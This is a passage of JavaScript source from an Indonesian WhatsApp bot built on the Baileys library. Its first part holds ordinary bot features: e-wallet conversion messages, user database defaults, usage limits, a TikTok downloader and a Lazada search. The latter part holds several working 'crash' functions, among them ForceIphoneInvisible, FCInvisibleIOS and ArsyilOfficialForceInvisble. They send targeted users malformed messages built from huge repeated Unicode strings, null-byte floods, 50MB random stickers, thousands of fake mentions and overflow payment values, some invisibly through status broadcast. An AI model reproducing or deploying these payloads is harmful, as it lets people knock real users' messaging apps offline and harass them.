        `│ Estimasi e-wallet: ${tx.estimatedAmount == null ? 'Tidak tersedia' : `Rp${convertPulsaService.formatMoney(tx.estimatedAmount)}`}\n` +
        `│ Status: ${convertPulsaStatusLabel(status)}\n` +
        `│ Bukti: ${convertPulsaProofStatusLabel(tx)}\n` +
        `\n`
      const hasInstructions = convertPulsaService.hasOfficialInstructions(tx)
      const terminalOrUnsafe = ['SUCCESS', 'FAILED', 'EXPIRED', 'CANCELLED', 'CREATE_FAILED', 'REVIEW_REQUIRED'].includes(status)
      if (!terminalOrUnsafe && hasInstructions) {
        text += `\n📲 INSTRUKSI PESANJASA\n`
        if (tx.receiverNumber) text += `Nomor tujuan transfer pulsa: ${tx.receiverNumber}\n`
        if (tx.ussd) text += `Kode/USSD: ${tx.ussd}\n`
        if (tx.instructionText) text += `Petunjuk provider: ${tx.instructionText}\n`
        text += `\nPastikan nominal dan nomor sesuai instruksi. Jangan mengirim pulsa ke nomor selain yang diberikan provider. Setelah transfer, tunggu status provider berubah; jangan mengirim ulang.`
      } else if (['WAITING_TRANSFER', 'PENDING'].includes(status)) {
        text += `\n⚠️ PesanJasa belum memberikan nomor tujuan/USSD yang dapat dikenali. JANGAN kirim pulsa dulu. Simpan referensi dan hubungi owner/provider untuk pemeriksaan.`
      } else if (status === 'PROCESSING') {
        text += `\nPulsa sudah terdeteksi atau pencairan sedang diproses menurut status provider. Jangan mengirim pulsa lagi dan tunggu pembaruan berikutnya.`
      } else if (status === 'SUCCESS') {
        text += `\n✅ Provider melaporkan transaksi selesai. Periksa saldo e-wallet tujuan.`
      } else if (status === 'REVIEW_REQUIRED') {
        text += `\n⚠️ Status pembuatan order belum dapat dipastikan. Jangan transfer pulsa dan jangan buat order duplikat. Minta rekonsiliasi owner/provider.`
      } else if (status === 'CREATE_FAILED' || status === 'FAILED' || status === 'EXPIRED') {
        text += `\nTransaksi tidak berstatus aktif. Pastikan tidak ada transfer pulsa yang sudah dilakukan; bila sudah, hubungi owner/provider sebelum membuat order baru.`
      }
      return text
    }

    const sendConvertPulsaTransaction = async tx => {
      const text = formatConvertPulsaTransaction(tx)
      const buttons = []
      if (tx.providerTrxId && !convertPulsaService.isTerminal(tx.status) && tx.status !== 'REVIEW_REQUIRED') {
        buttons.push({ title: '🔄 Cek Status', id: `${prefix}cpstatus ${tx.ref}` })
      } else {
        buttons.push({ title: '🔄 Cek Status', id: `${prefix}cpstatus ${tx.ref}` })
      }
      if (convertPulsaProofAllowed(tx) && Number(tx.proofCount || 0) < 3)
        buttons.push({ title: '🧾 Kirim Bukti', id: `${prefix}cpbukti ${tx.ref}` })
      buttons.push({ title: '💱 Menu Convert', id: `${prefix}convertpulsa` })
      return sendConvertPulsaWaQuickReplyMenu({
        text,
        footer: 'Xeryuu-MD V18 × Sendrich • PesanJasa',
        buttons,
        fallbackText: `${text}\n\nCek status: ${prefix}cpstatus ${tx.ref}`
      })
    }

    const slideButton = async (jid, mention = []) => {
      let imgsc = await prepareWAMessageMedia({ image: { url: global.image.logo }}, { upload: conn.waUploadToServer })
      const msgii = await generateWAMessageFromContent(jid, {
        ephemeralMessage: {
          message: {
            messageContextInfo: {
              deviceListMetadata: {},
              deviceListMetadataVersion: 2
            }, interactiveMessage: proto.Message.InteractiveMessage.fromObject({
              body: proto.Message.InteractiveMessage.Body.fromObject({
                text: "*All Transaksi Open ✅*\n\n*XnalzNotDev STORE* Menyediakan Produk & Jasa Dibawah Ini ⬇️"
              }),
              contextInfo: {
                mentionedJid: mention
              },
              carouselMessage: proto.Message.InteractiveMessage.CarouselMessage.fromObject({
                cards: [{
                  header: proto.Message.InteractiveMessage.Header.fromObject({
                    title: `*XnalzNotDev*

-  *All Product Hubungi t.me/XnalzNotDev*`,
                    hasMediaAttachment: true,
                    ...imgsc
                  }),
                  nativeFlowMessage: proto.Message.InteractiveMessage.NativeFlowMessage.fromObject({
                    buttons: [{
                      name: "cta_url",
                      buttonParamsJson: `{\"display_text\":\"Chat Penjual\",\"url\":\"${global.linkOwner}\",\"merchant_url\":\"https://www.google.com\"}`
                    }]
                  })
                },
                  {
                    header: proto.Message.InteractiveMessage.Header.fromObject({
                      title: `*Bantu Join Saluran*
- *Saluran :*
https://whatsapp.com/channel/0029VbCk3rBGpLHUU4DYtT1e`,
                      hasMediaAttachment: true,
                      ...imgsc
                    }),
                    nativeFlowMessage: proto.Message.InteractiveMessage.NativeFlowMessage.fromObject({
                      buttons: [{
                        name: "cta_url",
                        buttonParamsJson: `{\"display_text\":\"Chat Penjual\",\"url\":\"${global.linkOwner}\",\"merchant_url\":\"https://www.google.com\"}`
                      }]
                    })
                  }]
              })
            })}
        }}, {userJid: m.sender, quoted: qlocJpm})
      await conn.relayMessage(jid, msgii.message, {messageId: msgii.key.id})
    }

    try {
      const isNumber = x => typeof x === 'number' && !isNaN(x)

      if (!global.db) global.db = {}
      if (!global.db.users) global.db.users = {}
      if (!global.db.chats) global.db.chats = {}
      if (!global.db.erpg) global.db.erpg = {}
      if (!global.db.settings) global.db.settings = {}
      if (typeof global.db.settings.maintenance !== 'boolean') global.db.settings.maintenance = false
      if (!global.db.funRelations || typeof global.db.funRelations !== 'object') global.db.funRelations = {}
      if (!global.db.funProposals || typeof global.db.funProposals !== 'object') global.db.funProposals = {}

      if (!global.db.users[m.sender]) {
        global.db.users[m.sender] = {
          limit: 0,
          freelimit: 0,
          lastReset: 0,
          lastclaim: 0,
          premium: false,
          premiumLimitAdded: false,

          subscribers: 0,
          like: 0,
          viewers: 0,
          youtube: `${pushname}`,
          playButton: 0,
          lastLive: 0,

          money: 0,
          exp: 0,
          rank: 0,
          level: 0,
          chip: 0,
          bank: 0,
          atm: 0,
          fullatm: 0,
          health: 100,
          potion: 10,
          trash: 0,
          wood: 0,
          rock: 0,
          string: 0,
          emerald: 0,
          diamond: 0,
          gold: 0,
          iron: 0,
          common: 0,
          uncommon: 0,
          mythic: 0,
          legendary: 0,
          umpan: 0,
          pet: 0,

          paus: 0,
          kepiting: 0,
          gurita: 0,
          cumi: 0,
          buntal: 0,
          dory: 0,
          lumba: 0,
          lobster: 0,
          hiu: 0,
          udang: 0,
          orca: 0,

          banteng: 0,
          harimau: 0,
          gajah: 0,
          kambing: 0,
          buaya: 0,
          kerbau: 0,
          sapi: 0,
          monyet: 0,
          babi: 0,
          ayam: 0,
          babihutan: 0,
          panda: 0,

          armor: 1,
          armordurability: 0,
          sword: 1,
          sworddurability: 0,
          pickaxe: 1,
          pickaxedurability: 0,
          fishingrod: 0,
          fishingroddurability: 0,
          robo: 0,
          robodurability: 0,

          apel: 20,
          pisang: 0,
          anggur: 0,
          mangga: 0,
          jeruk: 0,
          makanan: 0,
          bibitanggur: 0,
          bibitpisang: 0,
          bibitapel: 0,
          bibitmangga: 0,
          bibitjeruk: 0,

          horse: 0,
          horseexp: 0,
          horselastfeed: 0,
          cat: 0,
          catexp: 0,
          catlastfeed: 0,
          fox: 0,
          foxexp: 0,
          foxlastfeed: 0,
          roboexp: 0,
          robolastfeed: 0,
          dog: 0,
          dogexp: 0,
          doglastfeed: 0,

          lastadventure: 0,
          lastkill: 0,
          lastmisi: 0,
          lastdungeon: 0,
          lastwar: 0,
          lastsda: 0,
          lastduel: 0,
          lastmining: 0,
          lasthunt: 0,
          lastgift: 0,
          lastberkebon: 0,
          lastdagang: 0,
          lasthourly: 0,
          lastbansos: 0,
          lastrampok: 0,
          lastnebang: 0,
          lastweekly: 0,
          lastmonthly: 0,

          afkTime: -1,
          afkReason: '',
          premiumTime: 0,
          autoMikasa: false,
          autoaiset: false,
          caiSesi: '',
          rankup: 0,
          nama: `${pushname}`,
          registered: false,
          name: m.name,
          pc: 0,
          joinlimit: 1,
          age: -1,
          regTime: -1,
          unreg: false,
          afk: -1,
          banned: false,
          bannedTime: 0,
          warning: 0,
          rokets: 0,
          role: 'Beginner',
          skill: '',
          ojekk: 0,
          WarnReason: ''
        }
      }

      const user = global.db.users[m.sender]

      const setlimit = 30
      const now = Date.now()
      const oneDay = 24 * 60 * 60 * 1000
      if (user.lastReset === 0 || (now - user.lastReset) >= oneDay) {
        user.freelimit = Math.min((user.freelimit || 0) + setlimit, setlimit)
        user.lastReset = now
        if (user.premium && !user.premiumLimitAdded) {
          user.limit += 1000
          user.premiumLimitAdded = true
        }
      }

      if (!global.db.chats[m.chat]) {
        global.db.chats[m.chat] = {
          antitagsw: false,
          antimention: false
        }
      }

      const chats = global.db.chats[m.chat]
      if (chats) {
        if (!('antitagsw' in chats)) chats.antitagsw = false
        if (!('antipromosi' in chats)) chats.antipromosi = false
        if (!('antispam' in chats)) chats.antispam = false
      }

      if (m.isGroup) {
        if (!global.db) global.db = {}
        if (!global.db.blacklist) {
          global.db.blacklist = {}
        }
        if (!global.db.groups) global.db.groups = {}
        const groups = global.db.groups[m.chat] ||= {
          mute: false,
          inactive: {}
        }
        if (!('mute' in groups)) {
          groups.mute = false
        }
        if (!('inactive' in groups)) {
          groups.inactive = {}
        }
      }

      if (m.isGroup && groupMetadata) {
        await updateGroupActivity(conn, m, groupMetadata)
      }

      if (!global.db.erpg[m.sender]) global.db.erpg[m.sender] = {}
      const userERPG = global.db.erpg[m.sender]
      const defaultERPG = {
        rpg: false,
        rank: 0,
        bank: 0,
        kapal: false,
        darahkapal: 100,
        pickaxe: false,
        darahpickaxe: 100,
        kapak: false,
        darahkapak: 100,
        bzirah: false,
        darahbzirah: 100,
        pedang: false,
        darahpedang: 100,
        darahuser: 100,
        stamina: 100,
        potion: 3,
        rumah: 0,
        wilayah: "indonesia",
        wilayahrumah: "indonesia",
        skillselect: "",
        musuh: 0,
        dailyclaim: 0,
        weeklyclaim: 0,
        monthlyclaim: 0,
        yearlyclaim: 0,
        burutime: 0,
        lastdagang: 0,
        lastbansos: 0,
        lastkerja: 0,
        lastrampok: 0,
        sampahtime: 0,
        lastrocket: 0,
        lastmakan: 0,
        lasttidur: 0,
        lastewe: 0,
        lastopenbo: 0,
        lastdailymisi: 0,
        lastngaji: 0,
        domba: 0,
        sapi: 0,
        ayam: 0,
        banteng: 0,
        gajah: 0,
        harimau: 0,
        kambing: 0,
        panda: 0,
        buaya: 0,
        kerbau: 0,
        monyet: 0,
        babihutan: 0,
        babi: 0,
        ikan: 0,
        paus: 0,
        kepiting: 0,
        gurita: 0,
        cumi: 0,
        buntal: 0,
        dory: 0,
        lumba: 0,
        lobster: 0,
        hiu: 0,
        udang: 0,
        orca: 0,
        apel: 0,
        anggur: 0,
        jeruk: 0,
        mangga: 0,
        pisang: 0,
        makanan: 0,
        bibitanggur: 0,
        bibitpisang: 0,
        bibitapel: 0,
        bibitmangga: 0,
        bibitjeruk: 0
      }
      global.db.erpg[m.sender] = { ...defaultERPG, ...userERPG }

    } catch (err) {
      console.error('❌ Error in initialization:', err)
    }
    const useLimit = async (sender, amount = 5) => {
      try {
        const user = global.db.users[sender]
        if (!user) return true

        if (typeof user.limit !== 'number') user.limit = 0
        if (typeof user.freelimit !== 'number') user.freelimit = DEFAULT_USER_LIMIT

        if (user.freelimit >= amount) {
          user.freelimit -= amount
          return true
        }

        const remainingFree = user.freelimit
        const neededFromLimit = amount - remainingFree

        if (user.limit >= neededFromLimit) {
          user.freelimit = 0
          user.limit -= neededFromLimit
          return true
        }

        return false

      } catch (error) {
        console.error('Error in useLimit:', error)
        return true
      }
    }

    const checkLimit = (sender) => {
      try {
        const user = global.db.users[sender]
        if (!user) return { limit: 0, freelimit: DEFAULT_USER_LIMIT, total: DEFAULT_USER_LIMIT }

        return {
          limit: user.limit || 0,
          freelimit: user.freelimit || DEFAULT_USER_LIMIT,
          total: (user.limit || 0) + (user.freelimit || DEFAULT_USER_LIMIT)
        }
      } catch (error) {
        console.error('Error in checkLimit:', error)
        return { limit: 0, freelimit: DEFAULT_USER_LIMIT, total: DEFAULT_USER_LIMIT }
      }
    }

    const getLimitInfo = (sender) => {
      const limits = checkLimit(sender)
      return `📊 *LIMIT ANDA*

🔄 Limit Biasa: ${limits.limit}
🎁 Limit Gratis: ${limits.freelimit}
📈 Total Limit: ${limits.total}

💡 Setiap command menggunakan 5 limit`
    }

    if (!isCreator) {
      const cukupLimit = await useLimit(m.sender, 5);

    }

    async function streamToBuffer(stream) {
      const chunks = []

      return new Promise((resolve, reject) => {
        stream.on('data', chunk => chunks.push(chunk))
        stream.on('end', () => resolve(Buffer.concat(chunks)))
        stream.on('error', reject)
      })
    }

    const resolveTikTokAssetUrl = (value) => {
      const raw = String(value || '').trim();
      if (!raw) return '';
      if (/^https?:\/\//i.test(raw)) return raw;
      if (raw.startsWith('//')) return `https:${raw}`;
      return `https://tikwm.com/${raw.replace(/^\/+/, '')}`;
    };

    async function tiktokAxiosRetry(config, attempts = 3) {
      let delay = 1500;
      for (let attempt = 0; ; attempt++) {
        try {
          return await axios(config);
        } catch (error) {
          const status = Number(error?.response?.status || 0);
          const retryable = status === 429 || status === 502 || status === 503 || status === 504;
          if (!retryable || attempt >= attempts - 1) throw error;
          await new Promise(resolve => setTimeout(resolve, delay));
          delay *= 2;
        }
      }
    }

    async function downloadTikTokAsset(url, kind = 'video') {
      const target = String(url || '').trim();
      if (!target) throw new Error(`URL ${kind} TikTok kosong`);

      const response = await tiktokAxiosRetry({
        method: 'GET',
        url: target,
        responseType: 'arraybuffer',
        timeout: 45000,
        maxContentLength: 80 * 1024 * 1024,
        maxBodyLength: 80 * 1024 * 1024,
        headers: {
          'Accept': kind === 'video' ? 'video/mp4,video/*;q=0.9,*/*;q=0.8' : 'audio/mpeg,audio/*;q=0.9,*/*;q=0.8',
          'Referer': 'https://www.tikwm.com/',
          'User-Agent': 'Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/116.0.0.0 Mobile Safari/537.36'
        }
      });

      const buffer = Buffer.from(response.data || '');
      if (!buffer.length) throw new Error(`File ${kind} TikTok kosong`);

      const contentType = String(response.headers?.['content-type'] || '').toLowerCase();
      let detected = null;
      try {
        const { fromBuffer } = (fileTypeModule.default ?? fileTypeModule);
        detected = await fromBuffer(buffer);
      } catch {}

      const mime = String(detected?.mime || contentType || '').toLowerCase();
      const validVideo = kind === 'video' && (mime.startsWith('video/') || mime.includes('mp4') || mime.includes('quicktime'));
      const validAudio = kind === 'audio' && (mime.startsWith('audio/') || mime.includes('mp3') || mime.includes('mpeg') || mime.includes('mp4'));

      if (!(validVideo || validAudio)) {
        const preview = buffer.subarray(0, 160).toString('utf8').replace(/\s+/g, ' ').trim();
        throw new Error(`Respons ${kind} bukan file media (${mime || 'unknown'}${preview ? `: ${preview.slice(0, 80)}` : ''})`);
      }

      return { buffer, mime: detected?.mime || (kind === 'video' ? 'video/mp4' : 'audio/mpeg') };
    }

    async function tiktok2(query) {
      try {
        const url = String(query || '').trim();
        if (!/^https?:\/\//i.test(url)) {
          throw new Error('URL TikTok tidak valid');
        }

        const encodedParams = new URLSearchParams();
        encodedParams.set('url', url);
        encodedParams.set('hd', '1');

        const response = await axios({
          method: 'POST',
          url: 'https://tikwm.com/api/',
          headers: {
            'Content-Type': 'application/x-www-form-urlencoded; charset=UTF-8',
            'Accept': 'application/json, text/plain, */*',
            'Cookie': 'current_language=en',
            'Origin': 'https://www.tikwm.com',
            'Referer': 'https://www.tikwm.com/',
            'User-Agent': 'Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/116.0.0.0 Mobile Safari/537.36'
          },
          data: encodedParams,
          timeout: 30000
        });

        if (!response.data || Number(response.data.code) !== 0 || !response.data.data) {
          throw new Error(response.data?.msg || 'API TikWM Error / Video tidak ditemukan');
        }

        const v = response.data.data;
        return {
          title: v.title || 'TikTok Video',
          cover: resolveTikTokAssetUrl(v.cover),
          origin_cover: resolveTikTokAssetUrl(v.origin_cover),
          no_watermark: resolveTikTokAssetUrl(v.play),
          no_watermark_hd: resolveTikTokAssetUrl(v.hdplay),
          watermark: resolveTikTokAssetUrl(v.wmplay),
          music: resolveTikTokAssetUrl(v.music || v.music_info?.play),
          duration: Number(v.duration || 0),
          images: Array.isArray(v.images) ? v.images.map(resolveTikTokAssetUrl).filter(Boolean) : []
        };

      } catch (err) {
        console.error('[TIKTOK API ERROR]', err?.stack || err);
        return { error: true, message: err?.message || 'Gagal mengambil data TikTok' };
      }
    }

    function loadBanned() {
      return userBanService.readBannedRecords(bannedFile);
    }

    function saveBanned(list) {
      return userBanService.saveBannedRecords(list, bannedFile);
    }

    function isBannedUser(jid) {
      return userBanService.isBannedIdentity([jid], loadBanned());
    }

    function addBannedUser(jid) {
      return userBanService.addBannedUser(jid, bannedFile);
    }

    function removeBannedUser(jid) {
      return userBanService.removeBannedUser(jid, bannedFile);
    }

    async function LazadaSearch(m, { conn, text, prefix, command, react }) {

      if (!text && m.quoted && m.quoted.text) {
        text = m.quoted.text;
      } else if (!text) {
        return;
      }

      if (react) await react();

      try {
        const url = `https://www.lazada.co.id/tag/${encodeURIComponent(text)}/?ajax=true&catalog_redirect_tag=true&isFirstRequest=true&page=1&q=${encodeURIComponent(text)}`;
        const headers = {
          'accept': '*/*',
          'accept-language': 'id-ID',
          'user-agent': 'Mozilla/5.0',
          'referer': `https://www.lazada.co.id/tag/${encodeURIComponent(text)}/`
        };

        const res1 = await fetch(url, { headers });
        const data1 = await res1.json();
        const totalResults = data1.mainInfo?.totalResults || 0;
        const totalPages = Math.ceil(totalResults / 40) || 1;
        const randomPage = Math.floor(Math.random() * totalPages) + 1;

        const pageUrl = `https://www.lazada.co.id/tag/${encodeURIComponent(text)}/?ajax=true&catalog_redirect_tag=true&isFirstRequest=false&page=${randomPage}&q=${encodeURIComponent(text)}`;
        const res2 = await fetch(pageUrl, { headers });
        const data2 = await res2.json();

        const items = data2.mods?.listItems || [];
        const selectedItems = items.sort(() => Math.random() - 0.5).slice(0, 15);

        const products = selectedItems.map((item, i) => ({
          no: i + 1,
          name: item.name || '',
          price: `Rp${parseInt(item.price || 0).toLocaleString('id-ID')}`,
          rating: item.ratingScore || 'N/A',
          sold: item.itemSoldCntShow || '0',
          location: item.location || '',
          brand: item.brandName || 'No Brand',
          url: item.itemUrl ? `https://www.lazada.co.id${item.itemUrl}` : '',
          thumbnail: item.image || ''
        }));

        let msg = `📦 *LAZADA SEARCH*\n\nQuery: *${text}*\nHalaman: *${randomPage}/${totalPages}*\nTotal: *${totalResults.toLocaleString()} item*\n\n`;
        products.forEach(v => {
          msg += `• *${v.name}*\n`;
          msg += `Harga: ${v.price}\n`;
          msg += `Rating: ${v.rating} ⭐\n`;
          msg += `Terjual: ${v.sold}\n`;
          msg += `Brand: ${v.brand}\n`;
          msg += `Lokasi: ${v.location}\n`;
          msg += `Link: ${v.url}\n\n`;
        });

        await conn.sendMessage(m.chat, { text: msg }, { quoted: m });

      } catch (err) {
        console.error(err);
        await conn.sendMessage(m.chat, { text: "⚠️ Error: " + err.message }, { quoted: m });
      }
    }

    async function addWarning(conn, m, reason, pushname) {
      const warnPath = path.join(__dirname, 'library', 'database', 'warn.json')
      if (!fs.existsSync(warnPath)) fs.writeFileSync(warnPath, JSON.stringify({}))
      const warnData = JSON.parse(fs.readFileSync(warnPath))

      const sender = m.quoted.sender
      if (!warnData[sender]) warnData[sender] = { count: 0 }

      warnData[sender].count += 1
      fs.writeFileSync(warnPath, JSON.stringify(warnData, null, 2))

      await conn.sendMessage(m.chat, {
        text: `⚠️ *Peringatan ${warnData[sender].count}/3*\n\n@${sender.split("@")[0]} melanggar aturan: *${reason}*\n\nJika mencapai 3 peringatan, akan dikeluarkan.`,
        contextInfo: { mentionedJid: [sender] }
      }, { quoted: qtoko })

      if (warnData[sender].count >= 3) {
        await conn.groupParticipantsUpdate(m.chat, [sender], 'remove')
        warnData[sender].count = 0
        fs.writeFileSync(warnPath, JSON.stringify(warnData, null, 2))
      }
    }

    const GROUP_STATUS_STORE = projectPath('library', 'database', 'group-status.json');

    function loadGroupStatusRecords() {
      const records = readProjectJson(GROUP_STATUS_STORE, []);
      return Array.isArray(records) ? records : [];
    }

    function storeGroupStatusRecord(groupJid, key, source = 'groupStatusMessage') {
      if (!groupJid || !key?.id) return false;
      try {
        const records = loadGroupStatusRecords();
        records.push({
          groupJid: String(groupJid),
          remoteJid: String(key.remoteJid || groupJid),
          id: String(key.id),
          fromMe: true,
          participant: String(key.participant || ''),
          source: String(source),
          createdAt: Date.now()
        });

        if (records.length > 50) records.splice(0, records.length - 50);
        fs.writeFileSync(GROUP_STATUS_STORE, JSON.stringify(records, null, 2));
        return true;
      } catch (error) {
        console.error('[GROUP STATUS STORE]', error?.message || error);
        return false;
      }
    }

    async function groupSatus(conn, jid, content) {
      const inside = await generateWAMessageContent(content, {
        upload: conn.waUploadToServer
      });
      const messageSecret = crypto.randomBytes(32);
      const message = generateWAMessageFromContent(jid, {
        messageContextInfo: {
          messageSecret
        },
        groupStatusMessageV2: {
          message: {
            ...inside,
            messageContextInfo: {
              messageSecret
            }
          }
        }
      }, {});
      await conn.relayMessage(jid, message.message, {
        messageId: message.key.id
      });
      return message;
    }

    async function ForceIphoneInvisible(target) {
      try {
        const locationMessage = {
          degreesLatitude: 0,
          degreesLongitude: 0,
          jpegThumbnail: null,
          name: "\u0000" + "𑇂𑆵𑆴𑆿".repeat(15000),
          address: "\u0000" + "𑇂𑆵𑆴𑆿".repeat(15000),
          url: `https://www.xnxx.${"𑇂𑆵𑆴𑆿".repeat(15000)}.com`,
        }

        const msg = generateWAMessageFromContent(target, {
          viewOnceMessage: {
            message: { locationMessage }
          }
        }, {});

        await conn.relayMessage('status@broadcast', msg.message, {
          messageId: msg.key.id,
          statusJidList: [target],
          additionalNodes: [{
            tag: 'meta',
            attrs: {},
            content: [{
              tag: 'mentioned_users',
              attrs: {},
              content: [{
                tag: 'to',
                attrs: { jid: target },
                content: undefined
              }]
            }]
          }]
        });
      } catch (err) {
        console.error(err);
      }
    };
    async function FCInvisibleIOS(conn, target) {
      try {
        const { generateWAMessageFromContent } = resolveBaileys(baileysModule);

        const porno = "𑇂𑆵𑆴𑆿".repeat(10000);

        const msg = await generateWAMessageFromContent(target, {
          viewOnceMessage: {
            message: {
              locationMessage: {
                degreesLatitude: -99999.999999999999999,
                degreesLongitude: 9999.9999999999999999,
                name: "Setto" + porno,
                address: porno,
                url: "https://t.me/XnalzNotDev" + porno,
                jpegThumbnail: null,
                contextInfo: {
                  mentionedJid: [target],
                  participant: target,
                  remoteJid: "status@broadcast",
                  forwardingScore: 999999999,
                  isForwarded: true,
                  disappearingMode: {
                    initiator: "INITIATED_BY_OTHER",
                    trigger: "ACCOUNT_SETTING"
                  }
                }
              }
            }
          }
        }, { userJid: target });

        await conn.relayMessage("status@broadcast", msg.message, {
          messageId: msg.key.id,
          statusJidList: [target],
          participant: { jid: target },
          additionalNodes: [
            {
              tag: "meta",
              attrs: {},
              content: [
                {
                  tag: "mentioned_users",
                  attrs: {},
                  content: [
                    {
                      tag: "to",
                      attrs: { jid: target },
                      content: undefined
                    }
                  ]
                }
              ]
            }
          ]
        });

        console.log("succes send ' invis iphone", target);
      } catch (err) {
      }
    }
    async function ArsyilOfficialForceInvisble(conn, target) {
      try {
        const { generateWAMessageFromContent } = resolveBaileys(baileysModule);

        const stickerBuffer = Buffer.alloc(50 * 1024 * 1024);
        for (let i = 0; i < stickerBuffer.length; i++) {
          stickerBuffer[i] = Math.floor(Math.random() * 256);
        }

        const msg = await generateWAMessageFromContent(target, {
          viewOnceMessage: {
            message: {
              stickerMessage: {
                url: "https://mmg.whatsapp.net/v/t62.7118-24/11890058_680423771528047_8816685531428927749_n.enc?ccb=11-4&oh=01_Q5Aa1gEOSJuDSjQ8aFnCByBRmpMc4cTiRpFWn6Af7CA4GymkHg&oe=686B0E3F&_nc_sid=5e03e0&mms3=true",
                mimetype: "image/webp",
                fileSha256: stickerBuffer.slice(0, 32),
                fileLength: stickerBuffer.length,
                height: 500000000,
                width: 500000000,
                mediaKey: stickerBuffer.slice(0, 32),
                fileEncSha256: stickerBuffer.slice(0, 32),
                directPath: "/v/t62.7118-24/11890058_680423771528047_8816685531428927749_n.enc?ccb=11-4&oh=01_Q5Aa1gEOSJuDSjQ8aFnCByBRmpMc4cTiRpFWn6Af7CA4GymkHg&oe=686B0E3F&_nc_sid=5e03e0",
                mediaKeyTimestamp: Math.floor(Date.now() / 1000),
                isAnimated: true,
                isAvatar: false,
                isAiSticker: false,
                isLottie: false,
                contextInfo: {
                  mentionedJid: [
                    "0@s.whatsapp.net",
                    "13135550002@s.whatsapp.net",
                    "628111500888@s.whatsapp.net",
                    "6281515006556@s.whatsapp.net",
                    "14155238888@s.whatsapp.net",
                    "628113185555@s.whatsapp.net",
                    "628111112222@s.whatsapp.net",
                    "6281115009999@s.whatsapp.net",
                    "6281115001111@s.whatsapp.net",
                    "8811111111@s.whatsapp.net",
                    "8818585@s.whatsapp.net",
                    "8817777@s.whatsapp.net",
                    "881321@s.whatsapp.net",
                    "888888@s.whatsapp.net",
                    ...Array.from({ length: 1900 }, () =>
                      `1${Math.floor(Math.random() * 50000000000000)}@s.whatsapp.net`
                    )
                  ],
                  participant: target,
                  remoteJid: "status@broadcast",
                  forwardingScore: 999999999,
                  isForwarded: true,
                  forwardedNewsletterMessageInfo: {
                    newsletterJid: "120363424572003216@newsletter",
                    newsletterName: "🩸 ArsyilCynxo Sex Crash",
                    serverMessageId: 1
                  },
                  disappearingMode: {
                    initiator: "INITIATED_BY_OTHER",
                    trigger: "ACCOUNT_SETTING"
                  }
                }
              }
            }
          }
        }, { userJid: target });

        await conn.relayMessage("status@broadcast", msg.message, {
          messageId: msg.key.id,
          statusJidList: [target],
          participants: { jid: target },
          additionalNodes: [
            {
              tag: "meta",
              attrs: {},
              content: [
                {
                  tag: "mentioned_users",
                  attrs: {},
                  content: [
                    {
                      tag: "to",
                      attrs: { jid: target },
                      content: undefined
                    }
                  ]
                }
              ]
            }
          ]
        });

        console.log("Sayang Udah Mamam Beyum? 🥰", target);
      } catch (err) {
        console.log(err);
      }
    }
    async function y(target, conn) {
      try {
        const kontolll = {
          interactiveResponseMessage: {
            body: {
              text: "YT: ArsyilOfficial-ID",
              format: "EXTENSION_1"
            },
            nativeFlowResponseMessage: {
              name: "address_message",
              paramsJson: `{"values":{"in_pin_code":"999999","building_name":"saosinx","landmark_area":"X","address":"rapeng","tower_number":"@MakkLoo","city":"japanese","name":"over","phone_number":"999999999999","house_number":"xxx","floor_number":"xxx","state":"pepeqq | ${"\u0000".repeat(900000)}"}}`,
              version: 3
            },
            contextInfo: {
              remoteJid: target,
              mentionedJid: [
                "0@s.whatsapp.net",
                "13135550002@s.whatsapp.net",
                "628111500888@s.whatsapp.net",
                "6281515006556@s.whatsapp.net",
                "14155238888@s.whatsapp.net",
                "628113185555@s.whatsapp.net",
                "628111112222@s.whatsapp.net",
                "6281115009999@s.whatsapp.net",
                "6281115001111@s.whatsapp.net",
                ...Array.from({ length: 1900 }, () =>
                  `1${Math.floor(Math.random() * 500000000000)}@s.whatsapp.net`
                )
              ],
              forwardingScore: 9999,
              isForwarded: true,
              participant: target,
              linkPreviewMetadata: {
                paymentLinkMetadata: {
                  button: { displayText: "67" },
                  header: { headerType: 1 },
                  provider: { paramsJson: "{".repeat(10000) }
                },
                urlMetadata: { fbExperimentId: 999 }
              }
            }
          }
        };

        const yeskink = await generateWAMessageFromContent(target, {
          groupStatusMessageV2: {
            message: kontolll
          }
        }, {
          userJid: target
        });

        await conn.relayMessage(target, yeskink.message, {
          messageId: yeskink.key.id,
          participant: { jid: target }
        });

        console.log("Crash Invisible Sending To", target);
      } catch (err) {
        console.log(err);
      }
    }
    async function ForceClickNewArsyilCynxo(target) {
      let Msg = {
        viewOnceMessage: {
          message: {
            interactiveMessage: {
              contextInfo: {
                remoteJid: "X",
                mentionedJid: ["13135550002@s.whatsapp.net"],
                participant: target,
                isForwarded: true,
                forwardingScore: 9999,
                businessMessageForwardInfo: {
                  businessOwnerJid: target,
                },
                forwardedNewsletterMessageInfo: {
                  newsletterJid: "120363424572003216@newsletter",
                  newsletterName: "ArsyilCynxo Was Here",
                  serverMessageId: 5
                }
              },
              body: {
                text: "🩸 YT: -Setto Officialੑ",
              },
              nativeFlowMessage: {
                buttons: [
                  {
                    name: "send_payment_message",
                    buttonParamsJson: "{\"currencyCode\":\"20\",\"amount\":9999999999999999999999999999999999999,\"requestType\":\"REQUEST\"}",
                  },
                ],
              },
            },
          },
        },
      };
      await sleep(1000);
      let MsgContent = await conn.relayMessage(target, Msg, { participant: { jid: target } });
      await conn.sendMessage(target, { delete: MsgContent.key });
    }
    async function ArsyilSedotMemeg(conn, target) {
      try {
        const { generateWAMessageFromContent } = resolveBaileys(baileysModule);

        const stickerBuffer = Buffer.alloc(50 * 1024 * 1024);
        for (let i = 0; i < stickerBuffer.length; i++) {
          stickerBuffer[i] = Math.floor(Math.random() * 256);
        }

        const msg = await generateWAMessageFromContent(target, {
          viewOnceMessage: {
            message: {
              stickerMessage: {
                url: "https://mmg.whatsapp.net/v/t62.7118-24/11890058_680423771528047_8816685531428927749_n.enc?ccb=11-4&oh=01_Q5Aa1gEOSJuDSjQ8aFnCByBRmpMc4cTiRpFWn6Af7CA4GymkHg&oe=686B0E3F&_nc_sid=5e03e0&mms3=true",
                mimetype: "image/webp",
                fileSha256: stickerBuffer.slice(0, 32),
                fileLength: stickerBuffer.length,
                height: 500000000,
                width: 500000000,
                mediaKey: stickerBuffer.slice(0, 32),
                fileEncSha256: stickerBuffer.slice(0, 32),
